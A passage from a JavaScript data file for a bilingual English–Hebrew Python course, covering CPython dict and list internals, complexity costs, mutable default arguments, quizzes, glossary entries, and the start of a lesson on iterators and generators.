<p>Back to the ticket. The function was <code>def add_tag(tag, tags=[])</code>, and now you can read it: one list, created once, with a name that every request shares. Restarting the worker ran <code>def</code> again and created a new empty list, so the bug seemed to be fixed until two customers met in the same worker.</p>
<p>What to remember: variables are labels on objects, equal objects must have equal hashes, and the cost of a line depends on the structure under it. Next, see what <code>for</code> and <code>with</code> do with the dunder methods from this lesson, in <a href="#/lesson/py-iterators-generators-decorators">iterators, generators and decorators</a>. When memory is the problem, continue to <a href="#/lesson/py-performance-memory">performance and memory</a>.</p>`,
        he: `<p><strong>dict</strong> ב-CPython (ה-"compact dict", מגרסה 3.6) הוא שני מערכים. אחד הוא טבלת <em>indices</em> דלילה. השני הוא מערך <em>entries</em> צפוף של <code>(hash, key, value)</code>, לפי סדר ההכנסה. כדי למצוא מפתח מחשבים <code>hash(key)</code>, משתמשים בביטים הנמוכים שלו כ-slot בטבלת ה-indices, ועוברים מה-slot לרשומה. שם משווים את ה-hash השמור, ואז את המפתח עצמו עם <code>==</code>.</p>
<p>אם מפתח אחר כבר תפס את ה-slot, בודקים slots אחרים בסדר מעורבל. לזה קוראים open addressing (החלופה, chaining, שומרת רשימה בכל slot). כשהטבלה מלאה בערך ב-2/3 היא גדלה, והכל מוכנס מחדש. הצעד הזה הוא O(n), אבל הוא נדיר מספיק כדי שהממוצע יישאר O(1).</p>
<p>שלושה דברים נובעים מהמבנה הזה:</p>
<ul>
<li>סדר ההכנסה הוא <strong>הבטחה של השפה מאז Python 3.7</strong>. בגרסה 3.6 הוא היה רק תוצר לוואי של מערך ה-entries הצפוף.</li>
<li>מחיקה משאירה slot מסוג "dummy", כדי שחיפושים שעברו דרכו ימשיכו לעבוד. אחרי הרבה מחיקות והכנסות, dict יכול להיות גדול יותר מהתוכן שלו.</li>
<li><code>set</code> הוא hash table דומה עם מפתחות בלבד, והוא לא מבטיח שום סדר.</li>
</ul>
<p><strong>list</strong> הוא פשוט יותר: מערך של מצביעים, 8 בתים כל אחד במכונת 64 ביט. כשהוא מתמלא, CPython מקצה בערך 1/8 יותר ממה שצריך, ועוד קבוע. אפשר לראות את זה קורה. הפקודה מדפיסה את האורך ואת הגודל בבתים, ורק כשהגודל משתנה:</p>
<pre>$ python -c "import sys; l=[]; [print(len(l), sys.getsizeof(l)) or l.append(0) for _ in range(18)]" | uniq -f1
0 56       # empty list object header
1 88       # capacity 4
5 120      # capacity 8
9 184      # capacity 16
17 248     # capacity 24   (CPython 3.12, 64-bit)</pre>
<p>בין הקפיצות, <code>append</code> רק כותב למקום פנוי. זו המשמעות של <strong>O(1) amortized</strong>: פעם בכמה זמן append אחד יקר, והממוצע קבוע. ל-<code>insert(0, x)</code> אין עזרה כזאת. הוא חייב להזיז את כל המצביעים מקום אחד, בכל קריאה, ולכן הוא O(n).</p>
<p>הטבלה מרכזת את העלויות שתצטרך הכי הרבה. בעמודה האחרונה נמצאים המקומות שבהם אנשים נפגעים:</p>
<table>
<tr><th>פעולה</th><th>ממוצע</th><th>שים לב</th></tr>
<tr><td><code>list.append / pop()</code></td><td>O(1) amortized</td><td>מדי פעם resize של O(n)</td></tr>
<tr><td><code>list.insert(0,x) / pop(0) / remove(x)</code></td><td>O(n)</td><td>לתורים השתמש ב-<code>collections.deque</code>: O(1) בשני הקצוות</td></tr>
<tr><td><code>x in list</code>, <code>list.index</code></td><td>O(n)</td><td>אם בודקים שייכות בתוך לולאה, המר ל-<code>set</code></td></tr>
<tr><td><code>list[i]</code>, <code>len()</code></td><td>O(1)</td><td></td></tr>
<tr><td><code>list[a:b]</code></td><td>O(b-a)</td><td>slicing מעתיק</td></tr>
<tr><td><code>list.sort() / sorted()</code></td><td>O(n log n)</td><td>Timsort (עם מדיניות המיזוג Powersort מגרסה 3.11), יציב, O(n) על רצפים ממוינים</td></tr>
<tr><td><code>dict/set get, set, in, del</code></td><td>O(1)</td><td>O(n) במקרה הגרוע, בהתנגשויות פתולוגיות</td></tr>
<tr><td><code>heapq.heappush / heappop</code></td><td>O(log n)</td><td>רק min-heap; ל-max הופכים סימן</td></tr>
<tr><td><code>str += str</code> בתוך לולאה</td><td>O(n) כל פעם</td><td>השתמש ב-<code>"".join(parts)</code></td></tr>
</table>
<blockquote>💡 מהשטח: job של dedupe הריץ <code>if event_id not in seen_list</code> על 2M אירועים: בערך 2 טריליון השוואות, 40 דקות. החלפה של <code>seen_list</code> ל-<code>set</code> הורידה את זה ל-3 שניות. רוב ה-tickets של "Python איטי" הם פעולת O(n) בתוך לולאה.</blockquote>
<p>נחזור ל-ticket. הפונקציה הייתה <code>def add_tag(tag, tags=[])</code>, ועכשיו אתה יודע לקרוא אותה: list אחד, שנוצר פעם אחת, עם שם שכל הבקשות חולקות. הפעלה מחדש של ה-worker הריצה שוב את ה-<code>def</code> ויצרה list ריק חדש, ולכן הבאג נראה פתור עד ששני לקוחות נפגשו באותו worker.</p>
<p>מה לזכור: משתנים הם מדבקות על אובייקטים, לאובייקטים שווים חייב להיות hash שווה, והעלות של שורה תלויה במבנה שמתחתיה. בשיעור על <a href="#/lesson/py-iterators-generators-decorators">iterators, generators ו-decorators</a> תראה מה <code>for</code> ו-<code>with</code> עושים עם ה-dunder methods מכאן. וכשהבעיה היא זיכרון, המשך לשיעור על <a href="#/lesson/py-performance-memory">ביצועים וזיכרון</a>.</p>`
      }
    }
  ],
  diagram: "names (namespace dict)        heap objects\n  a  ─────────────┐\n                  ├──────▶  list [1, 2, 3, 4]   (id 0x7f..a0, refcount 2)\n  b  ─────────────┘\n  c  ────────────────────▶  int 257\n\ndict (compact, CPython 3.6+)\n  indices: [ -, 1, -, 0, -, -, 2, - ]      slot = hash(key) & (size-1), probe on collision\n  entries: 0:(h('api'), 'api', 8080)\n           1:(h('db'),  'db',  5432)       <- dense, insertion order\n           2:(h('redis'),'redis',6379)",
  handsOn: [
    { cmd: `python -c "a=[1]; b=a; b.append(2); print(a, a is b, id(a)==id(b))"`, what: { en: "Prove that assignment shares one object: both names see the mutation.", he: "הוכחה שהשמה חולקת אובייקט אחד: שני השמות רואים את השינוי." } },
    { cmd: `python -c "def f(x, acc=[]): acc.append(x); return acc
print(f(1), f(2), f.__defaults__)"`, what: { en: "See the mutable default argument living on the function object.", he: "תראה את ערך ברירת המחדל ה-mutable שחי על אובייקט הפונקציה." } },
    { cmd: `python -c "import sys; l=[]; [print(len(l), sys.getsizeof(l)) or l.append(0) for _ in range(40)]"`, what: { en: "Watch list over-allocation: the size jumps only every few appends.", he: "תראה את ה-over-allocation של list: הגודל קופץ רק כל כמה appends." } },
    { cmd: `python -c "print(hash('abc'))"; python -c "print(hash('abc'))"; PYTHONHASHSEED=0 python -c "print(hash('abc'))"`, what: { en: "String hashes change between processes unless PYTHONHASHSEED is fixed. Never persist hash().", he: "ה-hash של מחרוזות משתנה בין processes, אלא אם PYTHONHASHSEED קבוע. אל תשמור hash() לדיסק." } },
    { cmd: `python -m timeit -s "l=list(range(100_000)); s=set(l)" "99_999 in l"; python -m timeit -s "l=list(range(100_000)); s=set(l)" "99_999 in s"`, what: { en: "Measure O(n) list membership against O(1) set membership.", he: "מדוד שייכות O(n) ב-list מול שייכות O(1) ב-set." } }
  ],
  mnemonic: {
    en: "Labels, not boxes. Equal must hash equal. Defaults are born once. Append is cheap, insert(0) is a queue at the bank.",
    he: "מדבקות, לא קופסאות. שווים חייבים hash שווה. ברירות מחדל נולדות פעם אחת. append זול, insert(0) זה תור בבנק."
  },
  pitfalls: [
    { en: "Using <code>is</code> to compare numbers or strings. It works for small ints and interned strings in tests and fails in production on values outside the cache. Use <code>==</code>; keep <code>is</code> for None and sentinels.", he: "שימוש ב-is כדי להשוות מספרים או מחרוזות. זה עובד בבדיקות על מספרים קטנים ומחרוזות interned, ונכשל בפרודקשן על ערכים מחוץ ל-cache. השתמש ב-==, ושמור את is ל-None ול-sentinels." },
    { en: "Mutable default arguments (<code>def f(x, cache={})</code>): the object is created once at definition time and shared across all calls and requests in the worker.", he: "ערכי ברירת מחדל mutable (def f(x, cache={})): האובייקט נוצר פעם אחת בזמן ההגדרה ומשותף לכל הקריאות והבקשות ב-worker." },
    { en: "Overriding <code>__eq__</code> without <code>__hash__</code> (the class silently becomes unhashable), or hashing on mutable fields (objects vanish inside sets and dicts after mutation).", he: "דריסה של __eq__ בלי __hash__ (המחלקה הופכת בשקט ל-unhashable), או hash על שדות mutable (אובייקטים נעלמים בתוך sets ו-dicts אחרי שינוי)." },
    { en: "Assuming <code>.copy()</code> is deep. Nested dicts in configs and API payloads stay shared; mutate the copy and you mutate the original.", he: "להניח ש-copy() הוא העתקה עמוקה. dicts מקוננים ב-config וב-payloads של API נשארים משותפים; משנים את ההעתק ומשנים גם את המקור." }
  ],
  interview: [
    {
      q: { en: "Why must dictionary keys be immutable (hashable) in Python?", he: "למה מפתחות של dictionary ב-Python חייבים להיות immutable (hashable)?" },
      a: { en: "A dict is an open-addressing hash table: the entry's slot is computed from hash(key) at insertion. Lookup recomputes the hash and probes from that slot, then confirms with ==. If a key's hash could change after insertion, lookups would probe the wrong slots and the entry would be unreachable (and could duplicate). So the contract is: hash stable for the object's lifetime, and a == b implies hash(a) == hash(b). Mutable builtins (list, dict, set) have __hash__ = None; tuples are hashable only if their contents are; frozen dataclasses generate a hash from their fields.", he: "dict הוא hash table עם open addressing: ה-slot של הרשומה מחושב מ-hash(key) ברגע ההכנסה. חיפוש מחשב שוב את ה-hash, בודק מה-slot הזה והלאה ומאשר עם ==. אם ה-hash של מפתח היה יכול להשתנות אחרי ההכנסה, החיפוש היה בודק slots לא נכונים והרשומה הייתה בלתי נגישה (ואולי גם משוכפלת). לכן החוזה: hash יציב לכל חיי האובייקט, ו-a == b גורר hash(a) == hash(b). ל-builtins שהם mutable (list, dict, set) יש __hash__ = None; tuple הוא hashable רק אם התוכן שלו hashable; frozen dataclass מייצר hash מהשדות." }
    },
    {
      q: { en: "Explain why list.append is O(1) but list.insert(0, x) is O(n). What would you use for a FIFO queue?", he: "הסבר למה list.append הוא O(1) אבל list.insert(0, x) הוא O(n). במה תשתמש לתור FIFO?" },
      a: { en: "A list is a contiguous array of pointers with spare capacity. append writes into the next free slot; when capacity runs out CPython reallocates about 12.5% larger plus a constant and copies the pointers, an O(n) step that happens rarely enough to average out to O(1) per append. insert(0) must shift all n pointers one place right every time. For FIFO use collections.deque (a doubly linked list of fixed-size blocks: O(1) append and popleft), or queue.Queue / asyncio.Queue when producers and consumers run concurrently.", he: "list הוא מערך רציף של מצביעים עם קיבולת פנויה. append כותב ל-slot הפנוי הבא; כשהקיבולת נגמרת CPython מקצה מחדש בערך 12.5% יותר ועוד קבוע ומעתיק את המצביעים, צעד של O(n) שקורה מספיק נדיר כדי שהממוצע יהיה O(1) ל-append. insert(0) חייב להזיז את כל n המצביעים מקום אחד ימינה בכל פעם. ל-FIFO השתמש ב-collections.deque (רשימה מקושרת דו-כיוונית של בלוקים בגודל קבוע: append ו-popleft ב-O(1)), או ב-queue.Queue / asyncio.Queue כשיש producers ו-consumers שרצים במקביל." }
    },
    {
      q: { en: "A colleague's function <code>def fetch(ids, cache={})</code> returns stale data for other customers. What happened?", he: "פונקציה של עמית, def fetch(ids, cache={}), מחזירה מידע ישן של לקוחות אחרים. מה קרה?" },
      a: { en: "The default dict is created once when def executes and lives on fetch.__defaults__, so it is a process-wide cache with no TTL, no size bound and no per-tenant key. In a gunicorn worker serving many requests it leaks data between requests and grows forever. Fix: use None as the default and create the dict inside; if a cache is actually wanted, make it explicit (functools.lru_cache with maxsize, or Redis with TTL and tenant in the key).", he: "ה-dict של ברירת המחדל נוצר פעם אחת כש-def רץ, וחי על fetch.__defaults__, כך שזה cache לכל ה-process בלי TTL, בלי הגבלת גודל ובלי מפתח לפי tenant. ב-worker של gunicorn שמשרת הרבה בקשות הוא מדליף מידע בין בקשות וגדל לנצח. תיקון: None כברירת מחדל ויצירת ה-dict בתוך הפונקציה; אם באמת רוצים cache, עושים אותו מפורש (functools.lru_cache עם maxsize, או Redis עם TTL ו-tenant בתוך המפתח)." }
    }
  ],
  quiz: [
    {
      q: { en: "After <code>a = [1, 2]; b = a; b = b + [3]</code>, what is <code>a</code>?", he: "אחרי a = [1, 2]; b = a; b = b + [3], מה הערך של a?" },
      options: [ { en: "[1, 2, 3]", he: "[1, 2, 3]" }, { en: "[1, 2]", he: "[1, 2]" }, { en: "TypeError", he: "TypeError" }, { en: "[3]", he: "[3]" } ],
      answer: 1,
      explain: { en: "<code>b + [3]</code> builds a new list and rebinds b; a still points at the original. (<code>b += [3]</code> would have mutated it in place and a would see [1, 2, 3].)", he: "b + [3] בונה list חדש וקושר אליו את b; a עדיין מצביע על המקורי. (b += [3] היה משנה אותו במקום, ואז a היה רואה [1, 2, 3].)" }
    },
    {
      q: { en: "You define <code>__eq__</code> on a class but not <code>__hash__</code>. What happens when you put an instance in a set?", he: "הגדרת __eq__ במחלקה בלי __hash__. מה קורה כשאתה מכניס מופע ל-set?" },
      options: [ { en: "It works using identity hash", he: "זה עובד עם hash לפי identity" }, { en: "TypeError: unhashable type", he: "TypeError: unhashable type" }, { en: "It works but duplicates are allowed", he: "זה עובד, אבל מותרים כפילויות" }, { en: "Python generates a hash from __dict__", he: "Python מייצר hash מתוך __dict__" } ],
      answer: 1,
      explain: { en: "Defining __eq__ sets __hash__ to None so the eq/hash contract cannot be silently broken. Define __hash__ over the same fields, or use @dataclass(frozen=True).", he: "הגדרה של __eq__ קובעת __hash__ = None, כדי שאי אפשר יהיה לשבור בשקט את החוזה בין eq ל-hash. הגדר __hash__ על אותם שדות, או השתמש ב-@dataclass(frozen=True)." }
    },
    {
      q: { en: "Why is membership testing <code>x in s</code> fast for a set but slow for a list?", he: "למה בדיקת שייכות x in s מהירה ב-set ואיטית ב-list?" },
      options: [ { en: "Sets are sorted and use binary search", he: "sets ממוינים ומשתמשים בחיפוש בינארי" }, { en: "Sets are hash tables: O(1) average; lists scan: O(n)", he: "sets הם hash tables: O(1) בממוצע; lists סורקים: O(n)" }, { en: "Lists are linked lists", he: "lists הם רשימות מקושרות" }, { en: "Sets are cached in CPU registers", he: "sets נשמרים ב-registers של ה-CPU" } ],
      answer: 1,
      explain: { en: "A set hashes x, jumps to a slot and compares a handful of entries. A list compares x with every element until it finds it.", he: "set מחשב hash ל-x, קופץ ל-slot ומשווה כמה רשומות בודדות. list משווה את x לכל איבר עד שהוא מוצא אותו." }
    },
    {
      q: { en: "Since which Python version is dict insertion order guaranteed by the language?", he: "מאיזו גרסה של Python סדר ההכנסה של dict מובטח על ידי השפה?" },
      options: [ { en: "2.7", he: "2.7" }, { en: "3.5", he: "3.5" }, { en: "3.7", he: "3.7" }, { en: "3.12", he: "3.12" } ],
      answer: 2,
      explain: { en: "CPython 3.6 preserved order as an implementation detail of the compact dict; 3.7 made it part of the language spec.", he: "ב-CPython 3.6 הסדר נשמר כפרט מימוש של ה-compact dict; ב-3.7 זה הפך לחלק מהגדרת השפה." }
    }
  ],
  related: ["py-iterators-generators-decorators", "py-typing-validation", "py-performance-memory", "pr-design-patterns", "pr-platforms"]
});

INFRA.glossary.push({ term: "Dunder method", track: "python", def: { en: "A special method named __like_this__ (e.g. __eq__, __len__, __enter__) that Python calls to implement syntax and builtins on your objects.", he: "מתודה מיוחדת עם שם בסגנון __like_this__ (למשל __eq__, __len__, __enter__) ש-Python קורא לה כדי לממש תחביר ופונקציות מובנות על האובייקטים שלך." }, lesson: "py-data-model", aliases: ["dunder methods", "magic method"] });
INFRA.glossary.push({ term: "Hashable", track: "python", def: { en: "An object with a hash that never changes during its lifetime and an __eq__ consistent with it; only hashable objects can be dict keys or set members.", he: "אובייקט עם hash שלא משתנה לאורך חייו ו-__eq__ שתואם לו; רק אובייקטים hashable יכולים להיות מפתחות ב-dict או איברים ב-set." }, lesson: "py-data-model", aliases: ["hashability", "unhashable"] });
INFRA.glossary.push({ term: "Mutable default argument", track: "python", def: { en: "A default like def f(x=[]) that is evaluated once at definition time and shared by every call, a classic source of leaked state.", he: "ערך ברירת מחדל כמו def f(x=[]) שמחושב פעם אחת בזמן ההגדרה ומשותף לכל הקריאות; מקור קלאסי לדליפת state." }, lesson: "py-data-model" });
INFRA.glossary.push({ term: "Shallow copy", track: "python", def: { en: "A new outer container that still references the same inner objects (list(x), x.copy()); copy.deepcopy copies recursively.", he: "מיכל חיצוני חדש שעדיין מצביע על אותם אובייקטים פנימיים (list(x), x.copy()); copy.deepcopy מעתיק רקורסיבית." }, lesson: "py-data-model", aliases: ["deep copy", "deepcopy"] });

INFRA.lessons.push({
  id: "py-iterators-generators-decorators",
  track: "python",
  order: 2,
  icon: "🔁",
  level: 2,
  minutes: 18,
  title: { en: "Iterators, Generators, Closures, Decorators and Context Managers", he: "Iterators, Generators, Closures, Decorators ו-Context Managers" },
  tldr: {
    en: "A for loop is just iter() + next() until StopIteration. Generators make that protocol lazy, so a pipeline can stream a 50 GB log in constant memory. Closures capture variables, not values (hence the lambda-in-loop bug). A decorator is a function that wraps a function; use functools.wraps. A context manager guarantees cleanup with __enter__/__exit__ or @contextmanager.",
    he: "לולאת for היא רק iter() ועוד next() עד StopIteration. Generators הופכים את הפרוטוקול הזה לעצל, כך ש-pipeline יכול לעבור על לוג של 50 GB בזיכרון קבוע. Closures תופסים משתנים, לא ערכים (מכאן הבאג של lambda בתוך לולאה). Decorator הוא פונקציה שעוטפת פונקציה; משתמשים ב-functools.wraps. Context manager מבטיח ניקוי בעזרת __enter__/__exit__ או @contextmanager."
  },
  intro: {
    en: `<p>Your first task on the new team sounds small: find the ten API paths that return the most errors. The logs are 50 GB of gzipped JSON, and the machine has 2 GB of RAM. You write a script that reads the lines into a list, parses them into a second list and counts. On yesterday's sample file it works. On the real directory the kernel kills it after a few minutes.</p>
<p>The fix doesn't need a bigger machine. It needs the protocol behind the <code>for</code> loop, which lets a program hold one line at a time. This lesson starts there and then uses the same few ideas to build things you'll meet in every Python codebase: closures, a retry decorator, and context managers that clean up after themselves.</p>`,
    he: `<p>המשימה הראשונה שלך בצוות החדש נשמעת קטנה: למצוא את עשרת ה-paths ב-API שמחזירים הכי הרבה שגיאות. הלוגים הם 50 GB של JSON דחוס ב-gzip, ולמכונה יש 2 GB של RAM. אתה כותב סקריפט שקורא את השורות ל-list, מפענח אותן ל-list שני וסופר. על קובץ הדוגמה מאתמול הוא עובד. על התיקייה האמיתית ה-kernel הורג אותו אחרי כמה דקות.</p>
<p>הפתרון הוא לא מכונה גדולה יותר. הוא נמצא בפרוטוקול שמאחורי לולאת <code>for</code>, שמאפשר לתוכנית להחזיק שורה אחת בכל רגע. השיעור מתחיל שם, ומשתמש באותם רעיונות כדי לבנות דברים שתפגוש בכל קוד Python: closures, decorator של retry, ו-context managers שמנקים אחרי עצמם.</p>`
  },
  analogy: {
    en: "A list is a buffet: every dish is cooked and on the table before you take the first bite, and the table must be big enough for all of it. A generator is a sushi conveyor: the chef makes the next plate only when you take the previous one, so the counter never holds more than a few plates, however long you eat. A decorator is a gift wrapper: the present inside is unchanged, but everyone who receives it goes through the wrapping first. A context manager is a hotel key card: you get the room on check-in and lose access at check-out, even if you leave in a hurry.",
    he: "list הוא מזנון: כל המנות מבושלות ועל השולחן לפני הביס הראשון, והשולחן חייב להיות גדול מספיק לכולן. generator הוא מסוע סושי: השף מכין את הצלחת הבאה רק כשלקחת את הקודמת, אז על הדלפק אף פעם אין יותר מכמה צלחות, לא משנה כמה זמן אתה אוכל. decorator הוא עטיפת מתנה: המתנה בפנים לא משתנה, אבל כל מי שמקבל אותה עובר קודם דרך העטיפה. context manager הוא כרטיס מפתח של מלון: מקבלים את החדר ב-check-in ומאבדים גישה ב-check-out, גם אם יוצאים בריצה."
  },
  sections: [
    {
      h: { en: "What a for loop really does", he: "מה לולאת for עושה באמת" },
      body: {
        en: `<p>Two words are easy to confuse here. An <strong>iterable</strong> is anything you can loop over: it has an <code>__iter__</code> method that returns an <strong>iterator</strong>. The iterator does the work. Its <code>__next__</code> returns the next item, or raises <code>StopIteration</code> when nothing is left, and its own <code>__iter__</code> returns itself. A <code>for</code> loop is exactly this:</p>
<pre>it = iter(obj)            # obj.__iter__()
while True:
    try:
        x = next(it)      # it.__next__()
    except StopIteration:
        break
    body(x)</pre>
<p>A <code>list</code> is an iterable but not an iterator. Each <code>iter(lst)</code> gives a fresh cursor, so you can loop over a list as many times as you like. A file object, a generator and the results of <code>map()/zip()/filter()</code> <em>are</em> iterators, so they give you <strong>one pass only</strong>. The second loop yields nothing, and there is no error. You can see it in the first example here:</p>
<pre>&gt;&gt;&gt; rows = map(str.upper, ["a", "b"])
&gt;&gt;&gt; list(rows), list(rows)
(['A', 'B'], [])          # exhausted after the first pass

&gt;&gt;&gt; from itertools import batched
&gt;&gt;&gt; for chunk in batched(range(10), 4): print(chunk)
(0, 1, 2, 3)
(4, 5, 6, 7)
(8, 9)                    # perfect for bulk API calls of max 4 items</pre>
<p>The second <code>list(rows)</code> is empty because the first one used up the iterator. The other example uses <code>itertools</code>, the standard toolbox for iterators. <code>batched</code> (3.12+) cuts a stream into tuples of N. You'll also use <code>islice</code> (take N items lazily), <code>chain</code>, <code>groupby</code> (the input must be sorted!), <code>tee</code> and <code>pairwise</code> (3.10+).</p>
<blockquote>⚠️ Production tip: a function that receives "an iterable" and loops over it twice (once to validate, once to process) works in tests with a list and silently processes nothing in production when someone passes a generator. Either document "sequence", call <code>list()</code> once at the top, or do it in one pass.</blockquote>
<p>One pass sounds like a limitation. For a 50 GB log it's exactly what you want, if you can write such an iterator without a class full of methods.</p>`,
        he: `<p>יש כאן שתי מילים שקל לבלבל ביניהן. <strong>iterable</strong> הוא כל דבר שאפשר לעבור עליו בלולאה: יש לו מתודה <code>__iter__</code> שמחזירה <strong>iterator</strong>. ה-iterator הוא זה שעובד. ה-<code>__next__</code> שלו מחזיר את הפריט הבא, או זורק <code>StopIteration</code> כשלא נשאר כלום, וה-<code>__iter__</code> שלו מחזיר את עצמו. לולאת <code>for</code> היא בדיוק זה:</p>
<pre>it = iter(obj)            # obj.__iter__()
while True:
    try:
        x = next(it)      # it.__next__()
    except StopIteration:
        break
    body(x)</pre>
<p><code>list</code> הוא iterable אבל לא iterator. כל <code>iter(lst)</code> נותן סמן חדש, ולכן אפשר לעבור על list כמה פעמים שרוצים. אובייקט קובץ, generator והתוצאות של <code>map()/zip()/filter()</code> <em>הם</em> iterators, ולכן יש להם <strong>מעבר אחד בלבד</strong>. הלולאה השנייה לא מחזירה כלום, ואין שום שגיאה. רואים את זה בדוגמה הראשונה כאן:</p>
<pre>&gt;&gt;&gt; rows = map(str.upper, ["a", "b"])
&gt;&gt;&gt; list(rows), list(rows)
(['A', 'B'], [])          # exhausted after the first pass

&gt;&gt;&gt; from itertools import batched
&gt;&gt;&gt; for chunk in batched(range(10), 4): print(chunk)
(0, 1, 2, 3)
(4, 5, 6, 7)
(8, 9)                    # perfect for bulk API calls of max 4 items</pre>
<p>ה-<code>list(rows)</code> השני ריק, כי הראשון כבר ניצל את ה-iterator עד הסוף. הדוגמה השנייה משתמשת ב-<code>itertools</code>, ארגז הכלים הסטנדרטי ל-iterators. הפונקציה <code>batched</code> (מגרסה 3.12) חותכת זרם ל-tuples בגודל N. תשתמש גם ב-<code>islice</code> (לקחת N פריטים בעצלות), ב-<code>chain</code>, ב-<code>groupby</code> (הקלט חייב להיות ממוין!), ב-<code>tee</code> וב-<code>pairwise</code> (מגרסה 3.10).</p>
<blockquote>⚠️ טיפ לפרודקשן: פונקציה שמקבלת "iterable" ועוברת עליו פעמיים (פעם לבדיקה, פעם לעיבוד) עובדת בבדיקות עם list, ובפרודקשן לא מעבדת כלום כשמישהו מעביר generator. או שתתעד שצריך sequence, או שתקרא ל-<code>list()</code> פעם אחת בהתחלה, או שתעשה הכל במעבר אחד.</blockquote>
<p>מעבר אחד נשמע כמו מגבלה. בלוג של 50 GB זה בדיוק מה שצריך, אם רק אפשר לכתוב iterator כזה בלי מחלקה מלאה במתודות.</p>`
      }
    },
    {
      h: { en: "Generators: 50 GB, one line at a time", he: "Generators: לוג של 50 GB, שורה אחת בכל פעם" },
      body: {
        en: `<p>A <strong>generator</strong> is the short way to write an iterator. When a function contains <code>yield</code>, calling it runs nothing and returns a generator object. The first <code>next()</code> runs the body up to the first <code>yield</code>, which hands out a value and pauses the function with its local variables and its position kept. The next <code>next()</code> continues from there.</p>
<p>One more tool makes generators easy to combine: <code>yield from sub</code> hands the work to another iterable (and forwards <code>send()</code>/<code>throw()</code> to it). Here is the whole log task. Read it from the bottom up, because the <code>Counter</code> at the end is what pulls everything:</p>
<pre>import gzip, json
from pathlib import Path
from collections import Counter

def read_lines(paths):
    for p in paths:
        opener = gzip.open if p.suffix == ".gz" else open
        with opener(p, "rt", encoding="utf-8", errors="replace") as f:
            yield from f                      # one line at a time

def parse(lines):
    for line in lines:
        try:
            yield json.loads(line)
        except json.JSONDecodeError:
            continue                          # count these in real code

def errors_only(events):
    return (e for e in events if e.get("status", 0) &gt;= 500)

paths = sorted(Path("/var/log/api").glob("access-*.log*"))
top = Counter(e["path"] for e in errors_only(parse(read_lines(paths))))
print(top.most_common(10))</pre>
<p>When <code>Counter</code> asks for an item, the request goes up the chain, and one line comes down. In memory there is one line, one dict and the Counter, whether the logs are 50 MB or 50 GB. With a list comprehension at each stage, the same code would try to hold all the lines and then all the parsed dicts, and that's the version that got killed.</p>
<p>The line with parentheses in <code>errors_only</code> is a <em>generator expression</em>. It differs from a list comprehension by one character on each side, and by everything in this table:</p>
<table>
<tr><th></th><th>List comprehension <code>[f(x) for x in xs]</code></th><th>Generator expression <code>(f(x) for x in xs)</code></th></tr>
<tr><td>Evaluation</td><td>Eager, all at once</td><td>Lazy, on demand</td></tr>
<tr><td>Memory for 1M ints</td><td>~8 MB of pointers plus the objects</td><td>~200 bytes (the frame)</td></tr>
<tr><td>Reusable / indexable / <code>len()</code></td><td>Yes</td><td>No: one pass, no len</td></tr>
<tr><td>Faster when</td><td>You need all results, or iterate several times (small data)</td><td>Streaming, early exit (<code>any()</code>, <code>next()</code>), huge or infinite input</td></tr>
</table>
<p>Lazy isn't always better. For small data that you need twice, a list is simpler and faster. For a big file, the type of the brackets decides whether the program survives:</p>
<blockquote>💡 Real world: <code>sum(len(l) for l in open(path))</code> counts the characters in a 20 GB file using about 10 MB RSS. <code>sum([len(l) for l in open(path)])</code> (note the brackets) builds a list of 200M ints first.</blockquote>
<p>A paused generator remembers its variables. Ordinary nested functions remember variables too, in a way that surprises almost everyone once.</p>`,
        he: `<p><strong>generator</strong> הוא הדרך הקצרה לכתוב iterator. כשפונקציה מכילה <code>yield</code>, הקריאה לה לא מריצה כלום ומחזירה אובייקט generator. ה-<code>next()</code> הראשון מריץ את הגוף עד ה-<code>yield</code> הראשון, שמוציא ערך החוצה ומשהה את הפונקציה, כשהמשתנים המקומיים והמיקום שלה נשמרים. ה-<code>next()</code> הבא ממשיך משם.</p>
<p>עוד כלי אחד עוזר לחבר generators זה לזה: <code>yield from sub</code> מעביר את העבודה ל-iterable אחר (ומעביר אליו גם <code>send()</code>/<code>throw()</code>). הנה כל משימת הלוגים. קרא אותה מלמטה למעלה, כי ה-<code>Counter</code> שבסוף הוא מי שמושך את הכל:</p>
<pre>import gzip, json
from pathlib import Path
from collections import Counter

def read_lines(paths):
    for p in paths:
        opener = gzip.open if p.suffix == ".gz" else open
        with opener(p, "rt", encoding="utf-8", errors="replace") as f:
            yield from f                      # one line at a time

def parse(lines):
    for line in lines:
        try:
            yield json.loads(line)
        except json.JSONDecodeError:
            continue                          # count these in real code

def errors_only(events):
    return (e for e in events if e.get("status", 0) &gt;= 500)

paths = sorted(Path("/var/log/api").glob("access-*.log*"))
top = Counter(e["path"] for e in errors_only(parse(read_lines(paths))))
print(top.most_common(10))</pre>
<p>כש-<code>Counter</code> מבקש פריט, הבקשה עולה במעלה השרשרת, ושורה אחת יורדת בחזרה. בזיכרון יש שורה אחת, dict אחד וה-Counter, בין אם הלוגים שוקלים 50 MB או 50 GB. עם list comprehension בכל שלב, אותו קוד היה מנסה להחזיק את כל השורות ואז את כל ה-dicts, וזו בדיוק הגרסה שנהרגה.</p>
<p>השורה עם הסוגריים העגולים ב-<code>errors_only</code> היא <em>generator expression</em>. ההבדל בכתיבה בינה לבין list comprehension הוא תו אחד בכל צד, וההבדל בהתנהגות הוא כל מה שבטבלה:</p>
<table>
<tr><th></th><th>List comprehension <code>[f(x) for x in xs]</code></th><th>Generator expression <code>(f(x) for x in xs)</code></th></tr>
<tr><td>חישוב</td><td>מיידי, הכל בבת אחת</td><td>עצל, לפי דרישה</td></tr>
<tr><td>זיכרון ל-1M מספרים</td><td>~8 MB של מצביעים ועוד האובייקטים</td><td>~200 בתים (ה-frame)</td></tr>
<tr><td>שימוש חוזר, אינדקס, <code>len()</code></td><td>כן</td><td>לא: מעבר אחד, בלי len</td></tr>
<tr><td>עדיף כש-</td><td>צריך את כל התוצאות או לעבור כמה פעמים (מידע קטן)</td><td>streaming, יציאה מוקדמת (<code>any()</code>, <code>next()</code>), קלט ענק או אינסופי</td></tr>
</table>
<p>עצל הוא לא תמיד טוב יותר. למידע קטן שצריך פעמיים, list פשוט ומהיר יותר. בקובץ גדול, סוג הסוגריים קובע אם התוכנית תשרוד:</p>
<blockquote>💡 מהשטח: <code>sum(len(l) for l in open(path))</code> סופר את התווים בקובץ של 20 GB עם בערך 10 MB של RSS. <code>sum([len(l) for l in open(path)])</code> (שים לב לסוגריים המרובעים) בונה קודם list של 200M מספרים.</blockquote>
<p>generator מושהה זוכר את המשתנים שלו. גם פונקציות מקוננות רגילות זוכרות משתנים, בדרך שמפתיעה כמעט כל אחד פעם אחת.</p>`
      }
    },
    {
